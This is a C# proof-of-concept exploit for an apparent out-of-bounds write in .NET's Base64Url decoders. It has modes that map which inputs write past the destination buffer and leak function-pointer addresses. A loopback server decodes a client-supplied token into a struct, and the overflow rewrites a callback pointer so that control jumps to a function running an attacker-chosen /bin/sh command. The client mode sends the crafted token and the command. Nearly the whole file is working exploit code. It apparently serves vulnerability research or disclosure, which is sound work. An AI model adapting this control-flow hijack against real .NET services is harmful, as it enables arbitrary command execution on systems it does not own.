using System;
using System.Buffers;
using System.Buffers.Text;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using System.Threading;

namespace Esc3009;

[StructLayout(LayoutKind.Explicit, Size = 64)]
unsafe struct PartialHeader
{
    [FieldOffset(0)] public byte Tag;
    [FieldOffset(1)] public fixed byte Token[47];
    [FieldOffset(48)] public delegate* unmanaged<int> Callback;
}

static unsafe class Program
{
    const string Alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
    static bool Arm64 => RuntimeInformation.ProcessArchitecture == Architecture.Arm64;
    static bool X64 => RuntimeInformation.ProcessArchitecture == Architecture.X64;
    static int SrcLen => Arm64 ? 66 : 45;
    static int DestLen => Arm64 ? 47 : 31;
    static int TrialCount => int.TryParse(Environment.GetEnvironmentVariable("ESC3_TRIALS"), out int n) && n > 0 ? n : 20;
    static string Cmd(string name, string dflt) => Environment.GetEnvironmentVariable(name) ?? dflt;

    static string PendingCommand = "";

    static void PrintEnv()
    {
        var corelib = typeof(object).Assembly.Location;
        string sha = "";
        try { using var fs = File.OpenRead(corelib); using var h = SHA256.Create(); sha = Convert.ToHexString(h.ComputeHash(fs)).ToLowerInvariant(); } catch { }
        bool avx2 = false, avx512vbmi = false; bool adv = false;
        try { if (X64) { avx2 = System.Runtime.Intrinsics.X86.Avx2.IsSupported; avx512vbmi = System.Runtime.Intrinsics.X86.Avx512Vbmi.IsSupported; } } catch { }
        try { if (Arm64) { adv = System.Runtime.Intrinsics.Arm.AdvSimd.Arm64.IsSupported; } } catch { }
        Console.WriteLine($"ENV|arch={RuntimeInformation.ProcessArchitecture}|os={RuntimeInformation.OSDescription}|uid_user={Environment.UserName}|runtime={Environment.Version}|avx2={avx2}|avx512vbmi={avx512vbmi}|advsimd={adv}");
        Console.WriteLine($"ENV|corelib={corelib}|sha256={sha}");
    }

    static byte[] TriggerValue(int value)
    {
        int srcLen = SrcLen;
        var s = new byte[srcLen];
        for (int i = 0; i < s.Length; i++) s[i] = (byte)'A';
        if (Arm64)
        {
            s[60] = (byte)'A'; s[61] = (byte)'A';
            s[62] = (byte)Alphabet[(value >> 6) & 3];
            s[63] = (byte)Alphabet[value & 63];
        }
        else
        {
            s[28] = (byte)'A'; s[29] = (byte)'A';
            s[30] = (byte)Alphabet[(value >> 6) & 3];
            s[31] = (byte)Alphabet[value & 63];
        }
        return s;
    }

    static void EncodeGroup(byte[] src, int groupStart, int b0, int b1, int b2)
    {
        src[groupStart] = (byte)Alphabet[b0 >> 2];
        src[groupStart + 1] = (byte)Alphabet[((b0 & 3) << 4) | (b1 >> 4)];
        src[groupStart + 2] = (byte)Alphabet[((b1 & 0xF) << 2) | (b2 >> 6)];
        src[groupStart + 3] = (byte)Alphabet[b2 & 63];
    }

    static void CanonMode()
    {
        PrintEnv();
        Console.WriteLine($"CANON|arm64={Arm64}|src={SrcLen}|dest={DestLen}");
        foreach (bool chars in new[] { false, true })
        {
            int match = 0, threw = 0, done = 0;
            var observed = new HashSet<byte>();
            for (int v = 0; v < 256; v++)
            {
                var src = TriggerValue(v);
                var chs = new char[src.Length];
                for (int i = 0; i < src.Length; i++) chs[i] = (char)src[i];
                var buf = new byte[DestLen + 32];
                for (int i = 0; i < buf.Length; i++) buf[i] = 0xAA;
                OperationStatus st = OperationStatus.Done;
                fixed (byte* p = buf)
                {
                    try
                    {
                        if (chars) st = Base64Url.DecodeFromChars(chs, new Span<byte>(p, DestLen), out _, out _);
                        else st = Base64Url.DecodeFromUtf8(src, new Span<byte>(p, DestLen), out _, out _);
                    }
                    catch (ArgumentOutOfRangeException) { threw++; st = OperationStatus.InvalidData; }
                    catch (Exception) { threw++; st = OperationStatus.InvalidData; }
                }
                byte got = System.Threading.Volatile.Read(ref buf[DestLen]);
                observed.Add(got);
                if (got == (byte)v) match++;
                if (st == OperationStatus.Done) done++;
            }
            Console.WriteLine($"CANON|{(chars ? "chars" : "utf8")}|match={match}/256|threw={threw}|done={done}|distinct={observed.Count}|values=[{string.Join(",", observed)}]");
        }
        foreach (var (name, srcLen, destLen, final) in new (string, int, int, bool)[] {
            ("final_false", SrcLen, DestLen, false), ("short_src", Arm64 ? 64 : 44, DestLen, true), ("dest_minus1", SrcLen, DestLen - 1, true), ("dest_plus1", SrcLen, DestLen + 1, true) })
        {
            var s = new byte[srcLen]; for (int i = 0; i < s.Length; i++) s[i] = (byte)'A';
            var buf = new byte[destLen + 32]; for (int i = 0; i < buf.Length; i++) buf[i] = 0xAA;
            fixed (byte* p = buf)
            {
                try
                {
                    var st = Base64Url.DecodeFromUtf8(s, new Span<byte>(p, destLen), out int c, out int w, final);
                    Console.WriteLine($"CTRL|{name}|status={st}|consumed={c}|written={w}|oobIdx=0x{System.Threading.Volatile.Read(ref buf[destLen]):X2}");
                }
                catch (Exception ex)
                {
                    Console.WriteLine($"CTRL|{name}|ex={ex.GetType().Name}|oobIdx=0x{System.Threading.Volatile.Read(ref buf[destLen]):X2}");
                }
            }
        }
    }

    static byte DecodeSentinel(byte[] src, int destLen, bool chars, out OperationStatus status, out bool ex, out byte[] buf)
    {
        buf = new byte[destLen + 96];
        for (int i = 0; i < buf.Length; i++) buf[i] = 0xAA;
        char[] chs = null;
        if (chars) { chs = new char[src.Length]; for (int i = 0; i < src.Length; i++) chs[i] = (char)src[i]; }
        status = OperationStatus.Done; ex = false;
        fixed (byte* p = buf)
        {
            try
            {
                if (chars) status = Base64Url.DecodeFromChars(chs, new Span<byte>(p, destLen), out _, out _);
                else status = Base64Url.DecodeFromUtf8(src, new Span<byte>(p, destLen), out _, out _);
            }
            catch (ArgumentOutOfRangeException) { ex = true; }
            catch (Exception) { ex = true; }
        }
        return 0;
    }

    static void ShapesMode()
    {
        PrintEnv();
        foreach (bool chars in new[] { false, true })
        {
            int scanned = 0, oobShapeCount = 0, maxOob = 0;
            var shapeLines = new List<string>();
            var byDelta = new SortedDictionary<int, int>();
            var byRem = new SortedDictionary<int, int>();
            var byOob = new SortedDictionary<int, int>();
            var byDistinct = new SortedDictionary<int, int>();
            for (int L = 24; L <= 400; L++)
            {
                int dec = Base64Url.GetMaxDecodedLength(L);
                for (int d = Math.Max(0, dec - 12); d <= dec + 2; d++)
                {
                    var src = new byte[L];
                    for (int i = 0; i < L; i++) src[i] = (byte)'A';
                    DecodeSentinel(src, d, chars, out OperationStatus st, out bool ex, out byte[] buf);
                    int oob = 0; int firstIdx = -1; byte firstVal = 0;
                    var changed = new List<int>();
                    for (int i = d; i < buf.Length; i++)
                    {
                        if (buf[i] != 0xAA)
                        {
                            oob++;
                            if (firstIdx < 0) { firstIdx = i; firstVal = buf[i]; }
                            if (changed.Count < 8) changed.Add(i);
                        }
                    }
                    scanned++;
                    if (oob > 0)
                    {
                        oobShapeCount++;
                        if (oob > maxOob) maxOob = oob;
                        byDelta[d - dec] = byDelta.GetValueOrDefault(d - dec) + 1;
                        byRem[L % 4] = byRem.GetValueOrDefault(L % 4) + 1;
                        byOob[oob] = byOob.GetValueOrDefault(oob) + 1;
                        var distinctParts = new List<string>();
                        int maxDistinct = 0;
                        foreach (int idx in changed)
                        {
                            int g = idx / 3; int pos = idx % 3;
                            if (g * 4 + 3 >= L) { distinctParts.Add($"idx{idx}:nongroup"); continue; }
                            var vals = new HashSet<byte>();
                            var s2 = new byte[L];
                            for (int i = 0; i < L; i++) s2[i] = (byte)'A';
                            for (int v = 0; v < 256; v++)
                            {
                                int b0 = 0, b1 = 0, b2 = 0;
                                if (pos == 0) b0 = v; else if (pos == 1) b1 = v; else b2 = v;
                                EncodeGroup(s2, g * 4, b0, b1, b2);
                                DecodeSentinel(s2, d, chars, out _, out _, out byte[] b3);
                                vals.Add(b3[idx]);
                            }
                            if (vals.Count > maxDistinct) maxDistinct = vals.Count;
                            if (vals.Count <= 8) distinctParts.Add($"idx{idx}:distinct={vals.Count}:vals=[{string.Join(",", vals)}]");
                            else distinctParts.Add($"idx{idx}:distinct={vals.Count}");
                        }
                        byDistinct[maxDistinct] = byDistinct.GetValueOrDefault(maxDistinct) + 1;
                        shapeLines.Add($"OOB|{(chars ? "chars" : "utf8")}|src={L}|dest={d}|delta={d - dec}|rem={L % 4}|oobBytes={oob}|firstIdx={firstIdx}|firstVal=0x{firstVal:X2}|st={st}|ex={ex}|" + string.Join("|", distinctParts));
                    }
                }
            }
            Console.WriteLine($"SHAPESCAN|kind={(chars ? "chars" : "utf8")}|srcMin=24|srcMax=400|scanned={scanned}|oobShapes={oobShapeCount}|maxOobBytes={maxOob}");
            Console.WriteLine($"SHAPESCAN|kind={(chars ? "chars" : "utf8")}|byDelta=[{string.Join(",", byDelta)}]|byRem=[{string.Join(",", byRem)}]|byOob=[{string.Join(",", byOob)}]|byDistinct=[{string.Join(",", byDistinct)}]");
            int shown = 0;
            foreach (var line in shapeLines)
            {
                if (shown >= 220) { Console.WriteLine($"SHAPESCAN|truncated|remaining={shapeLines.Count - shown}"); break; }
                Console.WriteLine(line); shown++;
            }
        }
    }

    static void PtrProbeMode()
    {
        delegate* unmanaged<int> safeFn = &SafeNative;
        delegate* unmanaged<int> privFn = &PrivNative;
        ulong s = (ulong)safeFn, p = (ulong)privFn;
        PrintEnv();
        Console.WriteLine($"PPROBE|safe=0x{s:X}|priv=0x{p:X}|safeLow=0x{s & 0xFF:X}|privLow=0x{p & 0xFF:X}|safeLow16=0x{s & 0xFFFF:X}|privLow16=0x{p & 0xFFFF:X}|same256={((s >> 8) == (p >> 8))}|same64k={((s >> 16) == (p >> 16))}");
    }

    static void Exec(string cmd)
    {
        try
        {
            var psi = new ProcessStartInfo("/bin/sh");
            psi.ArgumentList.Add("-c");
            psi.ArgumentList.Add(cmd);
            psi.RedirectStandardOutput = true;
            psi.RedirectStandardError = true;
            psi.UseShellExecute = false;
            using var p = Process.Start(psi);
            string o = p.StandardOutput.ReadToEnd();
            string e = p.StandardError.ReadToEnd();
            p.WaitForExit(30000);
            Console.WriteLine("EXEC_OUT|" + o.Trim().Replace("\n", "\\n"));
            if (e.Length > 0) Console.WriteLine("EXEC_ERR|" + e.Trim().Replace("\n", "\\n"));
        }
        catch (Exception ex) { Console.WriteLine("EXEC_EX|" + ex.GetType().Name + ":" + ex.Message); }
    }

    [UnmanagedCallersOnly]
    static int SafeNative()
    {
        return 7;
    }

    [UnmanagedCallersOnly]
    static int PrivNative()
    {
        Console.WriteLine("PRIV_NATIVE_CALLED|user=" + Environment.UserName);
        Console.Out.Flush();
        Exec(PendingCommand.Length > 0 ? PendingCommand : "echo PRIV_NATIVE_SHELL_OK; id -u");
        Console.Out.Flush();
        return 42;
    }

    static void ServeMode(int port, bool probeOnly)
    {
        delegate* unmanaged<int> safeFn = &SafeNative;
        delegate* unmanaged<int> privFn = &PrivNative;
        ulong s = (ulong)safeFn, p = (ulong)privFn;
        Console.WriteLine($"SPROBE|safe=0x{s:X}|priv=0x{p:X}|safeLow=0x{s & 0xFF:X}|privLow=0x{p & 0xFF:X}|same256={((s >> 8) == (p >> 8))}");
        if (probeOnly) { Console.Out.Flush(); return; }
        PrintEnv();
        var listener = new TcpListener(IPAddress.Loopback, port);
        listener.Start();
        Console.WriteLine("LISTENING|port=" + port + "|uid_user=" + Environment.UserName);
        Console.Out.Flush();
        while (true)
        {
            using var client = listener.AcceptTcpClient();
            using var stream = client.GetStream();
            using var reader = new StreamReader(stream, Encoding.ASCII, false, 4096, true);
            using var writer = new StreamWriter(stream, Encoding.ASCII, 4096, true) { AutoFlush = true };
            string line;
            try { line = reader.ReadLine(); } catch { continue; }
            if (line == null) continue;
            if (line == "QUIT") { writer.WriteLine("BYE"); break; }
            var parts = line.Split('\t', 2);
            string token = parts[0];
            PendingCommand = parts.Length > 1 ? parts[1] : "";
            PartialHeader h = default;
            PartialHeader* hp = &h;
            int ret = 999;
            hp->Callback = safeFn;
            try
            {
                Base64Url.DecodeFromUtf8(Encoding.ASCII.GetBytes(token), new Span<byte>(hp->Token, 47), out _, out _);
            }
            catch (ArgumentOutOfRangeException) { }
            catch (Exception ex) { Console.WriteLine("DEC_EX|" + ex.GetType().Name + ":" + ex.Message); }
            try { ret = hp->Callback(); }
            catch (Exception ex) { Console.WriteLine("CB_EX|" + ex.GetType().Name + ":" + ex.Message); }
            PendingCommand = "";
            try { writer.WriteLine("RESULT|ret=" + ret); } catch { }
        }
        listener.Stop();
    }

    static void ClientMode(int port, string kind, int value, string command)
    {
        PrintEnv();
        command = Environment.GetEnvironmentVariable("ESC3_CMD") ?? command;
        if (kind == "quit")
        {
            try
            {
                using var qc = new TcpClient();
                qc.Connect(IPAddress.Loopback, port);
                using var qs = qc.GetStream();
                using var qw = new StreamWriter(qs, Encoding.ASCII, 4096, true) { AutoFlush = true };
                using var qr = new StreamReader(qs, Encoding.ASCII, false, 4096, true);
                qw.WriteLine("QUIT");
                Console.WriteLine("CLIENT|mode=quit|resp=" + qr.ReadLine());
            }
            catch (Exception ex) { Console.WriteLine("CLIENT_EX|" + ex.GetType().Name + ":" + ex.Message); }
            return;
        }
        byte[] token;
        if (kind == "short") { token = new byte[Arm64 ? 64 : 44]; for (int i = 0; i < token.Length; i++) token[i] = (byte)'A'; }
        else token = TriggerValue(value);
        try
        {
            using var client = new TcpClient();
            client.Connect(IPAddress.Loopback, port);
            using var stream = client.GetStream();
            using var writer = new StreamWriter(stream, Encoding.ASCII, 4096, true) { AutoFlush = true };
            using var reader = new StreamReader(stream, Encoding.ASCII, false, 4096, true);
            writer.WriteLine(Encoding.ASCII.GetString(token) + "\t" + command);
            string resp = reader.ReadLine();
            Console.WriteLine($"CLIENT|mode={kind}|value=0x{value:X2}|len={token.Length}|resp={resp}|user={Environment.UserName}");
        }
        catch (Exception ex) { Console.WriteLine("CLIENT_EX|" + ex.GetType().Name + ":" + ex.Message); }
    }

    static int Main(string[] args)
    {
        string mode = args.Length > 0 ? args[0] : "env";
        switch (mode)
        {
            case "env": PrintEnv(); break;
            case "canon": CanonMode(); break;
            case "shapes": ShapesMode(); break;
            case "ptrprobe": PtrProbeMode(); break;
            case "serve": ServeMode(args.Length > 1 ? int.Parse(args[1]) : 18909, args.Length > 2 && args[2] == "probe"); break;
            case "client": ClientMode(args.Length > 1 ? int.Parse(args[1]) : 18909, args.Length > 2 ? args[2] : "value", args.Length > 3 ? Convert.ToInt32(args[3], 16) : 0x78, args.Length > 4 ? args[4] : "echo CLIENT_NO_CMD"); break;
            default: Console.WriteLine("unknown mode"); return 2;
        }
        return 0;
    }
}
